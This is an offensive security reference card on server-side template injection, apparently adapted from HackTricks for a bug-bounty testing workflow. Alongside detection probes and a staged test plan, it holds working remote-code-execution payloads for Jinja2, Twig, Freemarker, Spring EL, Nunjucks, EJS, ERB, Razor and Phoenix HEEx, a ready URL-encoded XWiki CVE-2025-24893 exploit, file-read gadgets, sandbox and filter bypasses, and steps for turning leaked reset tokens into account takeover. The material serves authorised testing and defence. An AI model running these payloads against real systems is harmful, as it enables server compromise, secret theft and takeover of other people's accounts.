# Server-Side Template Injection (SSTI)

`pentesting-web/ssti-server-side-template-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssti-server-side-template-injection/README.md)

> When request data, stored user content, or a string built from either becomes the SOURCE compiled by a template engine (Template()/from_string()/render of a user-controlled template name), an attacker injects template directives that the server evaluates — leading from expression evaluation to full RCE, file read, SSRF, context/secret disclosure, and account takeover.

## Fire when you see (fingerprints)
- Reflected or stored input appears in a rendered page/email/PDF/invoice/report where template-shaped probes change output
- Math probe {{7*7}} renders 49 (Jinja2/Twig/Nunjucks/Freemarker/Tornado/Jinjava), {{7*'7'}} -> 7777777 (Jinja2/Tornado) vs 49 (Twig/Freemarker)
- ${7*7}=49 (Freemarker/Thymeleaf/Spring EL/Java EL), <%= 7*7 %>=49 (ERB/Mojolicious/ASP/EJS), @(2+2) success (.NET Razor), #{7*7}=49 (Pug/Jade, legacy Freemarker)
- Error strings naming the engine on {{7/0}}/${7/0}/<%= 7/0 %>; 'Instantiating freemarker.template.utility.Execute is not allowed' = Freemarker SAFER_RESOLVER
- Engine objects leaking: {{_self}}/{{_self.env}} (Twig), {{config}}/{{settings.SECRET_KEY}} (Jinja2/Flask), com.hubspot.content.hubl.context.TemplateContextRequest (HuBL/Jinjava)
- Liquid fingerprint {{ 4 | plus: 2 }}=6; Scriban {{ 'a' * 5 }}=aaaaa, {{ date.now }}; Handlebars {{7*7}}=Error
- Code patterns in source review: environment.from_string(request...), Template(user_input), render params[:template], render inline:, res.render(view, req.query/req.body) (EJS), EEx.compile_string (Phoenix HEEx)
- Features that compose strings before render: report builders, notification/mail-template editors, CMS preview, invoice/export generators, error pages reflecting input
- XWiki footer 'XWiki Debian 15.10.x' + /xwiki/bin/view/Main/SolrSearch?media=rss&text= (CVE-2025-24893)
- Exposed Phoenix LiveView Storybook/component explorer/playground with /live/websocket traffic (psb-assign events)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a reflected/stored field plausibly reaches a server-rendered artifact. *do:* submit a benign canary via a profile display-name field / a report / a contact message / a support thread / a post, and via a partner-invoice PDF/export path; view the rendered page/email/PDF. *expect:* canary lands in server-generated output (PDF body, transactional mail, support reply, preview). *→* pass: P1 · fail: input never becomes template SOURCE → class absent, stop. Floor: template DATA ≠ SOURCE (card Notes) — reflection alone is not SSTI.
- [P0.2] register owned attacker A + victim B customer accounts + a partner account (for the invoice path); proxy on; fetch a per-request CSRF token (`<csrf-token>`) from a GET before each POST; baseline every candidate req/resp. PHPSESSID dies ~2-3 min — re-auth between bursts. Floor: benign markers only, no exfil, no DoS.

**P1 · Surface mapping** _(a PHP stack ⇒ Twig/Smarty/Latte most likely; a Nuxt/Node SSR host ⇒ Node engine)_
- [P1.1] a partner-invoice PDF/export generator — partner/order fields composed into an invoice template (classic export sink).
- [P1.2] Transactional mail (e.g. via an ESP such as Mailgun) — order-confirm / password-reset / email-change / support-reply templates carrying user-controlled name/order/message (card StyleSmuggler: executes at email-BUILD, no delivery/open needed).
- [P1.3] Stored content (a report / contact message / support thread / post) + a profile display-name — second-order render in a staff/admin portal or back to the customer.
- [P1.4] a Nuxt/Node SSR host — any server-rendered user string ⇒ distinct Node engine (Nunjucks/EJS/Vue) candidate.

**P2 · Detection probes** _(one variable; diff vs benign; separates SSTI from reflected XSS)_
- [P2.1] *do:* arithmetic probes `{{7*7}}` `${7*7}` `<%=7*7%>` `#{7*7}` `@(2+2)` + polyglot `${{<%[%'"}}%\` into each P1 sink, trigger render. *expect:* arithmetic evaluated (49 / 7777777 …) OR thrown error / altered reflection vs benign — not literal echo. *→* pass: P3 · fail: literal echo → likely XSS, next sink. Floor: benign math only.
- [P2.2] *do:* div-by-zero `{{7/0}}` `${7/0}` to force an engine-naming stack trace. *expect:* engine string in error (PHP stack ⇒ expect Twig/Smarty). *→* record engine → P3.
- [P2.3] *trigger:* blind/stored sink (invoice/email/admin-panel). *do:* write a unique OOB-token canary via a stored-content field (e.g. a report / support thread) (req A), trigger the downstream render/export/send (req B), watch the callback. *expect:* DNS/HTTP callback from the server render. *→* pass: P3. Floor: non-sensitive OOB token, low volume.

**P3 · Confirmation**
- [P3.1] *do:* pin the engine with discriminators — `{{7*'7'}}` (7777777 Jinja/Tornado vs 49 Twig/Freemarker) + the card's engine-identification tree (Twig `{{7*7}}`=49 & `{{7*'7'}}`=49; Smarty `{"ar"}`; Latte `{var $X="tt"}{$X}`); then baseline-vs-one-changed-variable at the same sink, reloading the editor before trusting a preview (card: a save ≠ persistence). *expect:* one engine pinned AND only the changed value flips evaluated-vs-literal. *→* pass: P4.

**P4 · Exploitation ladder** _(confirmed → demonstrated; benign markers only)_
- [P4.1] *do:* read context/secrets first (sandbox-safe) — `{{_self.env}}` (Twig) / `{{config}}` (Jinja) / `{{_context|json_encode}}`. *expect:* engine objects / config keys returned. *→* P4.2. Floor: read only enough to prove — do NOT dump secrets.
- [P4.2] *do:* engine-matched RCE gadget from card Payloads (Twig `registerUndefinedFilterCallback('system')`→`id`; Jinja `cycler…popen('id')`), command = `id`/`whoami`/`hostname` ONLY. *expect:* `uid=…`/hostname in output. *→* P5. Floor (scope): benign markers only, no file exfil, no lateral move — stop at execution proof; operator fires.
- [P4.3] *trigger:* sandbox blocks the gadget (Twig sandbox / Freemarker SAFER_RESOLVER). *do:* fall back to readable-context enumeration of OWN records. *expect:* own account fields rendered. *→* P5. Floor: own data only.

**P5 · Escalation & chaining**
- [P5.1] *do:* from the context read your own `reset_token`/magic-link; trigger forgot-password for YOUR account B, render B's record through the stored template, redeem the token → ATO (card Escalation; Related reset-password/account-takeover). *expect:* B taken over from A's session, both yours. *→* ceiling = ATO. Floor: both accounts owned; verify single-use/expiry.
- [P5.2] *do:* a partner-invoice stored template + vary ONLY the preview `object_id` (invoice/order/customer). *expect:* cross-object/cross-tenant render (ties to a partner/user-id BOLA lead). *→* stop on ONE redacted foreign record (floor: third-party PII); chain → IDOR/BOLA.
- [P5.3] *do:* if a Node SSR engine → `child_process` gadget (card Nunjucks/Jade); if any secret surfaces → an internal service (e.g. GitLab/Metabase on a sibling corporate host) password-reuse lead. *expect:* a documented chain. *→* P6. Floor: anything lateral or money-moving needs operator approval — do not fire.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline (benign) + modified (`{{7*7}}`/gadget) + the single changed variable + raw req/resp per rung + the rendered PDF/email/screenshot + OOB log for blind; video PoC (program prefers). Run the 8-gate; severity = demonstrated ceiling (RCE if `id` landed; else context-disclosure / ATO as actually shown) — never imagined.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control (e.g. "Twig sandbox blocked `?new`; context read only") + evidence path to this card's `## Live results` and engagement memory. Refutations first-class (e.g. "the partner-invoice path uses a non-template PDF lib — refuted").


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays baseline (benign canary → literal echo) vs the one changed value and observes the template directive EVALUATED server-side in the generated artifact (PDF/email/preview/admin-panel render) — arithmetic computed (`{{7*7}}`→`49`) where the baseline shows the literal; then, for the exec rung, a unique-token OOB callback from the target egress OR benign per-engine command output present only under injection. Blind/stored sinks confirm via the DNS/HTTP callback fired by the downstream render (req A writes, req B renders). The arithmetic/eval differential sets the floor; the OOB/output sets the RCE ceiling — never claim RCE off an arithmetic hit alone. Floor doctrine: template DATA ≠ SOURCE — reflection without evaluation is not SSTI.
- **Success shapes:** per-engine arithmetic/fingerprint `{{7*7}}`/`${7*7}`/`<%=7*7%>`/`#{7*7}`/`@(2+2)`→`49`, `{{7*'7'}}`→`7777777` (Jinja/Tornado) vs `49` (Twig/Freemarker), polyglot `${{<%[%'"}}%\`, div-by-zero engine-naming stack trace (`Instantiating freemarker.template.utility.Execute is not allowed` = Freemarker SAFER_RESOLVER); exec gadgets → command output `uid=`/hostname (Linux) / Windows output — Jinja `{{cycler.__init__.__globals__.os.popen('id').read()}}`, Twig `{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}`, Freemarker `?new()` Execute (`?api` when blocked), Spring EL `*{T(...Runtime)...exec('id')}`, Nunjucks `range.constructor(...child_process.execSync)`, EJS `settings[view options][outputFunctionName]` (CVE-2022-29078), ERB `<%= system('id') %>`, Phoenix HEEx `foo" pwned={elem(System.cmd(...),0)} a="` (CVE-2026-8467), XWiki Groovy (CVE-2025-24893). A missing engine/OS shape, or a blocked sandbox (Twig sandbox / Freemarker SAFER_RESOLVER), is `blocked-by-control`, not a negative; context read (`{{_self.env}}`/`{{config}}`/`{{_context|json_encode}}`) is an independent impact path.
- **Benign proof (floor):** benign math/marker eval first; read only enough context to prove (do NOT dump secrets); read-only command `id`/`whoami`/`hostname` ONLY via the engine-matched gadget, OR a unique OOB token for blind — stop at execution proof; no destructive gadget, no file exfil, no lateral move; ATO/BOLA chains on OWNED accounts only, one redacted foreign record then stop; operator fires.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: arithmetic/marker eval only (sandboxed, no exec) with exposed context/secret = High; a unique-token OOB callback or per-OS/engine command output observed = Critical (RCE). Sandbox / WAF char-stripping recorded as precondition or `blocked-by-control`, never folded into the band; a context-disclosure→ATO chain is scored at what was actually shown.
- **Fallback:** clean deterministic oracle (arithmetic/marker eval differential + unique-token OOB callback / per-OS command output); blind sinks via the OOB hit from the req-B render.

**Dedup:** per-input · key = each field/sink whose value becomes template SOURCE (host + route-template + the injected param, e.g. the invoice / mail-template / stored-content sink) — each its own source-trusting fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Fuzz the field with the polyglot ${{<%[%'"}}%\ and diff response vs benign data; look for thrown errors, missing/altered reflection, or evaluated output
- Plaintext context: submit {{7*7}}, ${7*7}, <%=7*7%>, #{7*7}, @(2+2) and check whether the arithmetic is evaluated (distinguishes SSTI from reflected XSS)
- Division-by-zero error probes ${7/0} {{7/0}} <%= 7/0 %> to force an engine-naming stack trace
- Discriminator probes to pin the engine: {{7*'7'}} (7777777 Jinja/Tornado vs 49 Twig/Freemarker), {{foobar}} (Nothing=Jinja/Twig, Error=Tornado/Handlebars), #{7*7} echoed literally vs evaluated
- Code context: mutate a parameter used in an expression (e.g. greeting=data.username}}hello) to see dynamic vs fixed output
- Stored/second-order: write a unique non-destructive canary in request A, trigger the downstream render workflow in request B (preview/export/send/background job), correlate output; use DNS/HTTP callback when the sink is blind
- Reload the editor before trusting a preview — a save response alone does not prove persistence
- Use the Template Injection Table polyglots and TInjA/SSTImap/Tplmap to auto-classify the 44 common engines


## Exploitation
- Jinja2 (Python): RCE without __builtins__ via {{ cycler.__init__.__globals__.os.popen('id').read() }} (also joiner/namespace, or self._TemplateReference__context.*); leak {{config}}/{{settings.SECRET_KEY}}
- Twig (PHP): {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}; {{['id']|filter('system')}}; file read {{'/etc/passwd'|file_excerpt(1,30)}}; constant('PHP_VERSION') to confirm PHP eval under sandbox
- Smarty (PHP): {system('ls')}, {php}echo `id`;{/php} (v<3), writeFile webshell gadget
- Freemarker (Java): <#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}; sandbox-bypass via classloader->ObjectWrapper->Execute (<2.3.30)
- Freemarker ?api built-in when ?new blocked (SAFER_RESOLVER/ALLOWS_NOTHING_RESOLVER): obj?api.class.getResourceAsStream for classpath/file read, build URI for file:// and http(s):// SSRF, reach RCE via a public static Gson field -> fromJson to instantiate Execute
- Spring/Thymeleaf/Spring EL/OGNL (Java): *{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}; Thymeleaf expression preprocessing __${...}__ ; Spring view manipulation __${...}__::.x
- Java generic: ${T(java.lang.Runtime).getRuntime().exec('...')}, ${T(java.lang.System).getenv()}; char-concat encoding of 'cat /etc/passwd' to dodge quote filters
- Velocity (Java): $class.inspect/forName Runtime.exec chain reading process stdout; Pebble old getClass().forName('java.lang.Runtime'); new Pebble (1).TYPE.forName(...).methods[6].invoke RCE
- Jinjava/HuBL (Java-HubSpot): {{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript').eval("...ProcessBuilder...")}}
- Groovy (Java): @groovy.transform.ASTTest(value={assert java.lang.Runtime.getRuntime().exec(cmd)})def x; base64/byte-array obfuscated this.evaluate variants
- XWiki SolrSearch (CVE-2025-24893): unauth GET /xwiki/bin/view(or get)/Main/SolrSearch?media=rss&text=}}}{{async async=false}}{{groovy}}println('id'.execute().text){{/groovy}}{{/async}} — output in RSS <title>
- Node engines — Jade/Pug: #{root.process.mainModule.require('child_process')...}; Nunjucks: {{range.constructor('return global.process.mainModule.require(...)execSync...')()}}; Handlebars prototype/with-block gadget; JsRender server {{:...constructor._load('child_process')...}}
- EJS render-options injection: settings[view options][outputFunctionName] (CVE-2022-29078) / client+escapeFunction gadget concatenated into compiled source; delimiter=NotExists to confirm; cache=0 forces recompile in prod
- vm2/isolated-vm escape: ={{ (function(){const require=this.process.mainModule.require;return require('child_process').execSync('id').toString();})() }}
- ERB/Slim (Ruby): <%= system('id') %>, <%= `ls /` %>, <%= File.open('/etc/passwd').read %>, Slim { %x|env| }; Rails render params[:template]/file:/inline: path-traversal (CVE-2016-0752 log poisoning)
- Python Tornado {{os.system('whoami')}} (import os); Mako <% import os %>${os.popen('id').read()}
- Razor/.NET: @System.Diagnostics.Process.Start('cmd.exe','/c ...'); reflection Assembly.LoadFile/Load(byte[]) to bypass blacklists (CVE-2024-9150)
- ASP classic: <%= CreateObject('Wscript.Shell').exec('powershell ...').StdOut.ReadAll() %>
- Phoenix LiveView HEEx: quote-breakout foo" pwned={elem(System.cmd('sh',['-c','id']),0)} a=" injected via psb-assign websocket event (CVE-2026-8467)
- Go text/template: {{ .System "ls" }} if object exposes a command method; {{.}} dumps struct, html/template define/template trick to bypass encoding
- LESS CSS preprocessor: @import (inline) fetches attacker-selected content into compiled CSS


## Escalation
- Expression evaluation -> OS command execution (RCE) via the engine-specific class-walker / Runtime.exec / child_process / Process.Start gadget
- Sandbox-blocked RCE -> enumerate readable template context: Twig {{_context|json_encode}} then {{users[0].password_hash}}/{{users[0].reset_token}}; Liquid/Scriban/Fluid enumerate user/customer/order/shop/settings for other-tenant data
- Disclosed reset_token/magic-link in context -> trigger forgot-password to mint a live token, render the victim record through the stored template, redeem token without mailbox = ACCOUNT TAKEOVER (verify single-use/expiry/original password)
- Stored template + object-selector -> vary only the preview object_id (invoice/customer/document) to break object-level AND tenant-level isolation
- Freemarker ?api -> classpath/file read -> SSRF (file:// and http(s)://) -> RCE via found Gson gadget
- XWiki RCE -> read /etc/xwiki/hibernate.cfg.xml hibernate.connection.password as a password-reuse lead (SSH only if auth actually succeeds; NoNewPrivileges blocks local SUID)
- StyleSmuggler (Magento/Adobe Commerce CVE-2026-75650): poison report/log/session/request-header/custom-option file; code runs when Magento renders the 'Payment Transaction Failed Reminder' email or via GraphQL styles — no email delivery/open needed


## Bypasses
- Filter on ${...}: try #{...}, *{...}, @{...}, ~{...}
- Quote/space filters: char-by-char T(java.lang.Character).toString(n).concat(...); $IFS or \x20 for spaces in Twig filter payloads
- Twig warning suppression for automated exploitation: {{['error_reporting','0']|sort('ini_set')}}
- Freemarker ?new blocked by TemplateClassResolver -> use ?api built-in (needs api_builtin_enabled / BeansWrapper; probe obj?has_api and obj?api.class.name)
- EJS outputFunctionName identifier-check (3.1.7) -> switch to client+escapeFunction gadget; Express 5 simple query parser -> send nested object as JSON/urlencoded body
- vm2/isolated-vm: reach this.process.mainModule.require even when 'Execute Command' nodes disabled
- Go html/template auto-encoding -> {{define "T1"}}payload{{end}}{{template "T1"}} invocation trick
- Jinja sandbox -> payloads not depending on __builtins__ (cycler/joiner/namespace __globals__)


## Payloads
```
{{7*7}} / {{7*'7'}} / ${7*7} / <%= 7*7 %> / #{7*7} / @(2+2)  (detection+fingerprint)
{{ cycler.__init__.__globals__.os.popen('id').read() }}  (Jinja2 no-builtins RCE)
{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}  (Twig RCE)
<#assign ex='freemarker.template.utility.Execute'?new()>${ ex('id')}  (Freemarker RCE)
*{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}  (Spring EL RCE)
/xwiki/bin/view/Main/SolrSearch?media=rss&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7Dprintln("id".execute().text)%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D%20  (CVE-2025-24893, URL-encode all, %20 not +)
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}  (Nunjucks)
GET /page?settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('id');s  (EJS CVE-2022-29078)
<%= system('id') %> / <%= `ls /` %>  (ERB)
foo" pwned={elem(System.cmd("sh",["-c","id"]),0)} a="  (Phoenix HEEx)
{{_context|json_encode}} then {{users[0].reset_token}}  (Twig context->ATO)
@System.Diagnostics.Process.Start("cmd.exe","/c echo RCE > C:/Windows/Tasks/test.txt");  (Razor)
```


## Tools
- TInjA (github.com/Hackmanit/TInjA) polyglot SSTI/CSTI scanner
- SSTImap (github.com/vladko312/sstimap)
- Tplmap (github.com/epinna/tplmap) --os-shell
- Template Injection Table (github.com/Hackmanit/template-injection-table) 44-engine polyglots
- PayloadsAllTheThings SSTI collection; SecLists template-engines-special-vars.txt; carlospolop Auto_Wordlists ssti.txt
- try.freemarker.apache.org for payload testing


## Notes
- Core doctrine: template SOURCE vs template DATA — passing request data as a value to render() is NOT SSTI; Jinja does not re-compile template syntax inside a value. Vuln only when request data/stored content/concatenated string becomes the compiled source, or when input picks the template name/file.
- A successful write does not prove execution — always trigger and confirm the downstream render stage; use OOB callback for blind sinks.
- Sandbox = allow/deny policy, not proof data is safe: even without RCE, exposed hashes/salts/API keys/session IDs/reset tokens are independent impact paths.
- Related BlackHat-15 PDF 'SSTI: RCE For The Modern Web App' is bundled with the page.


## Diagrams to review (not in text)
- `../../images/image (9).png` — Identification-by-payloads cheat table (0xAwali 'Template Engines Injection 101'): maps probe payloads to expected responses across many engines — use to pin the engine from a single response; text lists only a few of these mappings
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (9).png
- `../../images/image (7).png` — Cross-engine comparison chart for additional Java template syntax and payloads not fully restated in prose
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (7).png
- `../../images/image (6).png` — Cross-engine comparison chart of additional PHP engine fingerprints/payloads
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (6).png
- `../../images/image (1) (1).png` — Cross-engine comparison of additional Node.js template markers/payloads
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1) (1).png
- `../../images/image (1) (1) (1).png` — Second Node.js engine comparison image with further markers
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1) (1) (1).png
- `../../images/image (4).png` — Cross-engine comparison of other Ruby engine behaviors and payload styles
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (4).png
- `../../images/image (5).png` — Second Ruby engine comparison image
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (5).png
- `../../images/image (2) (1).png` — Cross-engine comparison of additional Python template engines
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (2) (1).png
- `../../images/image (3) (1).png` — Second Python engine comparison image
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (3) (1).png
- `../../images/image (8).png` — Go template engine detection/payload comparison image (width 375)
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (8).png


## Related
- pentesting-web/ssti-server-side-template-injection/jinja2-ssti.md
- pentesting-web/ssti-server-side-template-injection/el-expression-language.md
- generic-methodologies-and-resources/python/bypass-python-sandboxes
- pentesting-web/server-side-javascript-injection.md
- pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md
- pentesting-web/reset-password.md / account-takeover.md
- pentesting-web/xs-search/css-injection/less-code-injection.md
- network-services-pentesting/pentesting-web/flask.md
- CSTI (client-side template injection) — CSP-bypass sibling



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Rails render-to-RCE exploitation METHOD is weakened to a one-liner. Raw gives a concrete modern technique the card drops: detection probes GET /<route>/%2f and /%2fproc%2fself%2fcomm (dev error page shows `render params`, body contains `ruby`), and the Metasploit RCE path of uploading ERB as a multipart file so Rails keeps it as a Tempfile then rendering that file via its /proc/self/fd path. Card should add: current Rails no longer allows the old filesystem-search log-poisoning, so the multipart-Tempfile + %2fproc%2fself%2fcomm oracle is the usable vector.
- Phoenix LiveView HEEx exploitation delivery is named but not operable from the card. Raw documents how to actually fire it: fetch page/iframe, extract cookie+CSRF+data-phx-session+data-phx-static+Phoenix DOM IDs, convert http->ws, join parent/child LiveView topics, and send the five-field channel frame [join_ref,msg_ref,topic,event,payload] with the nested psb-assign payload. Card only says 'injected via psb-assign websocket event' — a hunter couldn't reproduce without the frame/topic-join mechanics.


## Engine identification tree (transcribed from the flagged chart, read 2026-12-03)
_0xAwali "Template Engines Injection 101" — walk these probes top-down; the matching branch names the engine:_
- `D{{="O"}}T` renders `DOT` ⇒ **doT** (JS)
- `#{7*7}` (`P#{XXXXXXX}ug`) ⇒ **Pug**
- `[[${session}]]` (`Thym[[${session}]]eleaf`) ⇒ **Thymeleaf**
- `{XXXXXXX}` (`Dus{XXXXXXX}tjs`) ⇒ **Dust.js**
- `{"ar"}` (`Sm{"ar"}ty`) ⇒ **Smarty** (PHP)
- `{var $X="tt"}{$X}` (`La{...}e`) ⇒ **Latte** (PHP)
- `#set($X="Velo")#set($Y="city")$X$Y` ⇒ **Velocity** (Java)
- `<%="j"_%>` → renders ⇒ **EJS**, else ⇒ **Underscore** (JS)
- `This{{printf "is "}}GO` then test whether `<` is HTML-encoded ⇒ Go **html/template** (encoded) vs **text/template** (raw)
- `Haml#{"OR"}Slim` ⇒ **Haml / Slim** (Ruby)
- `Erb<%="..."%>Erubis` ⇒ **ERB / Erubi / Erubis** (Ruby)
- `{{#if 0 includeZero=true}}Handlebars{{/if}}` ⇒ **Handlebars/Hogan/Pystache**, else ⇒ **Mustache**
- `Mako${" OR Chameleon OR "}Cheetah` → `<%doc</%doc>` ⇒ **Mako**, `<?python ?>` ⇒ **Chameleon**, else ⇒ **Cheetah**
- `Freemarker${" OR "}Groovy` → `${NUMBER?lower_abc}` ⇒ **Freemarker**, `${((char)NUMBER).toString()}` ⇒ **Groovy**
- `{{|reverse}}` ✓ → `{{|wordcount}}` ✓ ⇒ **Nunjucks** / ✗ ⇒ **Twig**;  `{{|reverse}}` ✗ ⇒ **Vue**
- `{{-Comment-}}` ⇒ **Blade** (Laravel)
- `{{ "<h1>Django OR Jinja2</h1>"|striptags }}` ✓ → `Djan{{ Jinja2.Django }}go` ✓ ⇒ **Django** / ✗ ⇒ **Jinja2**;  ✗ → `Torn{% comment %}ado` ✓ ⇒ **Tornado** / ✗ ⇒ **Bottle**
